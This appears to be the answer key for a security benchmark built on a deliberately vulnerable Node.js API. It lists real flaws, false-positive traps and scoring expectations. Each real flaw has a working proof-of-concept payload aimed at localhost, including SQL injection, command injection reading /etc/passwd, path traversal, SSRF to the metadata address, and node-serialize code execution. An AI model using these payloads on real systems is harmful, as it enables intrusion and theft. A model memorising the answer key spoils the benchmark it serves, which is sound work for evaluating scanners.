# Security Benchmark Target - Answer Key

## Summary Table

| ID | Type | CWE | Entry Point | Source File:Line | Sink File:Line | Multi-hop |
|----|------|-----|-------------|------------------|----------------|-----------|
| R1 | REAL | CWE-89 | GET /api/orders/search | routes/orders.js:20 | db/queries.js:45-48 | Y |
| R2 | REAL | CWE-78 | POST /api/reports/generate | routes/reports.js:11 | services/reportService.js:19 | Y |
| R3 | REAL | CWE-22 | GET /api/files/download | routes/files.js:19 | services/fileService.js:27 | Y |
| R4 | REAL | CWE-918 | POST /api/webhooks/send | routes/webhooks.js:10 | services/webhookService.js:12 | Y |
| R5 | REAL | CWE-79 | GET /api/users/activity/:userId | routes/users.js:71 | routes/users.js:80 | N |
| R6 | REAL | CWE-502 | POST /api/reports/process | routes/reports.js:45 | services/reportService.js:42 | Y |
| R7 | REAL | CWE-798 | POST /api/auth/login | middleware/auth.js:10 | middleware/auth.js:10 | N |
| R8 | REAL | CWE-307 | POST /api/auth/reset-password | routes/auth.js:70 | routes/auth.js:74-78 | N |
| R9 | REAL | CWE-362 | POST /api/files/access-check | routes/files.js:105 | services/fileService.js:68-79 | Y |
| R10 | REAL | CWE-362 | POST /api/coupons/redeem | routes/coupons.js:9 | db/queries.js:110-121 | Y |
| FP1 | FP-TRAP | CWE-89 | PUT /api/orders/:orderId/status | routes/orders.js:81-82 | db/queries.js:33 | N |
| FP2 | FP-TRAP | CWE-78 | POST /api/admin/system-info | routes/admin.js:27 | routes/admin.js:36 | N |
| FP3 | FP-TRAP | CWE-22 | GET /api/files/read | routes/files.js:34 | services/fileService.js:14-20 | Y |
| FP4 | FP-TRAP | CWE-918 | POST /api/webhooks/notify | routes/webhooks.js:42 | services/webhookService.js:48-58 | Y |
| FP5 | FP-TRAP | CWE-502 | POST /api/reports/schedule | routes/reports.js:84 | services/reportService.js:61 | N |
| FP6 | FP-TRAP | CWE-798 | N/A | middleware/auth.js:44 | middleware/auth.js:44 | N |
| FP7 | FP-TRAP | CWE-362 | POST /api/admin/transfer-funds | routes/admin.js:101 | db/queries.js:125-148 | Y |
| FP8 | FP-TRAP | CWE-89 | GET /api/reports/data | routes/reports.js:58 | db/queries.js:73-74 | Y |

## Real Vulnerabilities Detail

### R1: SQL Injection (CWE-89)
**Entry**: GET /api/orders/search?q=test
**Flow**: routes/orders.js:20 → db/queries.js:40 → db/queries.js:45-48
**Details**: User input from `req.query.q` flows unsanitized into SQL query with string interpolation.
**PoC**: 
```bash
curl "http://localhost:3000/api/orders/search?q=test'%20OR%20'1'='1" \
  -H "Authorization: Bearer TOKEN"
```

### R2: OS Command Injection (CWE-78)
**Entry**: POST /api/reports/generate
**Flow**: routes/reports.js:11 → services/reportService.js:19
**Details**: User-controlled filters passed to exec() via command string interpolation.
**PoC**:
```bash
curl -X POST http://localhost:3000/api/reports/generate \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"type":"sales","format":"pdf","filters":"{}; cat /etc/passwd"}'
```

### R3: Path Traversal (CWE-22)
**Entry**: GET /api/files/download?filename=../../etc/passwd
**Flow**: routes/files.js:19 → services/fileService.js:27
**Details**: User input directly concatenated into file path without validation.
**PoC**:
```bash
curl "http://localhost:3000/api/files/download?filename=../../etc/passwd" \
  -H "Authorization: Bearer TOKEN"
```

### R4: SSRF (CWE-918)
**Entry**: POST /api/webhooks/send
**Flow**: routes/webhooks.js:10 → services/webhookService.js:12
**Details**: User-supplied URL passed directly to axios.post without validation.
**PoC**:
```bash
curl -X POST http://localhost:3000/api/webhooks/send \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"url":"http://169.254.169.254/latest/meta-data/","payload":{}}'
```

### R5: XSS (CWE-79)
**Entry**: GET /api/users/activity/:userId?displayName=<script>alert(1)</script>
**Flow**: routes/users.js:71 → routes/users.js:80
**Details**: User input from query parameter rendered unescaped into HTML response.
**PoC**:
```bash
curl "http://localhost:3000/api/users/activity/1?displayName=<script>alert(1)</script>" \
  -H "Authorization: Bearer TOKEN"
```

### R6: Insecure Deserialization (CWE-502)
**Entry**: POST /api/reports/process
**Flow**: routes/reports.js:45 → services/reportService.js:42
**Details**: User input passed to node-serialize.unserialize() allowing code execution.
**PoC**:
```bash
curl -X POST http://localhost:3000/api/reports/process \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"serializedData":"{\"rce\":\"_$$ND_FUNC$$_function(){return require('"'"'child_process'"'"').execSync('"'"'id'"'"').toString()}()\"}"}'
```

### R7: Hardcoded Credential (CWE-798)
**Entry**: POST /api/auth/login
**Location**: middleware/auth.js:10
**Details**: JWT secret hardcoded as 'supersecretkey123!@#' used for token signing/verification.
**PoC**: JWT tokens can be forged using the hardcoded secret.

### R8: Weak Authentication (CWE-307)
**Entry**: POST /api/auth/reset-password
**Flow**: routes/auth.js:70-78
**Details**: Predictable reset token format (userId-timestamp) with no randomness, allows brute force.
**PoC**:
```bash
# Generate predictable token
TOKEN=$(echo -n "1-$(date +%s)000" | base64)
curl -X POST http://localhost:3000/api/auth/reset-password \
  -H "Content-Type: application/json" \
  -d "{\"token\":\"$TOKEN\",\"newPassword\":\"hacked\"}"
```

### R9: TOCTOU Race Condition (CWE-362)
**Entry**: POST /api/files/access-check
**Flow**: routes/files.js:105 → services/fileService.js:68-79
**Details**: Check-then-act pattern where access is checked, then file is written in separate operation.
**PoC**:
```bash
# Terminal 1: Legitimate request that passes check
while true; do
  curl -X POST http://localhost:3000/api/files/access-check \
    -H "Authorization: Bearer TOKEN" \
    -H "Content-Type: application/json" \
    -d '{"filename":"allowed.txt","content":"legitimate"}' &
done

# Terminal 2: Malicious request exploiting the race
while true; do
  rm /path/to/temp/access_allowed.txt
  touch /path/to/temp/access_malicious.txt
done
```

### R10: Double-Spend Race Condition (CWE-362)
**Entry**: POST /api/coupons/redeem
**Flow**: routes/coupons.js:9 → db/queries.js:110-121
**Details**: Non-atomic read-check-update allows multiple concurrent redemptions of same coupon.
**PoC**:
```bash
# Fire 10 parallel requests to redeem same coupon
for i in {1..10}; do
  curl -X POST http://localhost:3000/api/coupons/redeem \
    -H "Authorization: Bearer TOKEN" \
    -H "Content-Type: application/json" \
    -d '{"code":"TESTCOUPON"}' &
done
wait
```

## False-Positive Traps Detail

### FP1: Safe SQL with Validation
**Location**: routes/orders.js:81-82, db/queries.js:33
**Why Safe**: Status is validated against enum before use. Integer orderId is validated/cast before use.

### FP2: Safe Command Execution
**Location**: routes/admin.js:27-36
**Why Safe**: Command is checked against strict allowlist before execution.

### FP3: Safe Path Handling
**Location**: services/fileService.js:14-20
**Why Safe**: Path is resolved and checked to ensure it stays within base directory.

### FP4: Safe URL Fetching
**Location**: services/webhookService.js:48-58
**Why Safe**: Partner endpoints are hardcoded in a mapping, user only provides partnerId.

### FP5: Safe Internal Data Processing
**Location**: services/reportService.js:61
**Why Safe**: The schedule value is sanitized and only affects cron timing, not command execution.

### FP6: Non-Secret Test Key
**Location**: middleware/auth.js:44
**Why Safe**: 'pk_test_51234567890abcdef' is a publishable test key, not a secret.

### FP7: Atomic Transaction
**Location**: db/queries.js:125-148
**Why Safe**: Balance transfer uses database transaction with rollback, ensuring atomicity.

### FP8: Sanitized SQL Input
**Location**: db/queries.js:73-74
**Why Safe**: Category is sanitized to remove special characters before concatenation. While this looks like SQLi, the sanitization actually prevents injection.

## Scoring Key

### Expected Real Findings:
- routes/orders.js:20-27 (CWE-89)
- services/reportService.js:19 (CWE-78)
- services/fileService.js:27 (CWE-22)
- services/webhookService.js:12 (CWE-918)
- routes/users.js:80 (CWE-79)
- services/reportService.js:42 (CWE-502)
- middleware/auth.js:10 (CWE-798)
- routes/auth.js:74-78 (CWE-307)
- services/fileService.js:68-79 (CWE-362)
- db/queries.js:110-121 (CWE-362)

### Expected NO Findings (False Positives):
- routes/orders.js:81-82: NO finding expected
- routes/admin.js:36: NO finding expected
- services/fileService.js:14-20: NO finding expected
- services/webhookService.js:48-58: NO finding expected
- services/reportService.js:61: NO finding expected
- middleware/auth.js:44: NO finding expected
- db/queries.js:125-148: NO finding expected
- db/queries.js:73-74: NO finding expected

## CWE Mapping Notes

Some findings may be reported with adjacent CWEs:
- CWE-89 (SQL Injection) may be reported as CWE-943 (Improper Neutralization)
- CWE-78 (OS Command) may be reported as CWE-77 (Command Injection)
- CWE-362 (Race Condition) may be reported as CWE-367 (TOCTOU)
- CWE-307 (Improper Restriction) may be reported as CWE-916 (Insufficient Password Strength)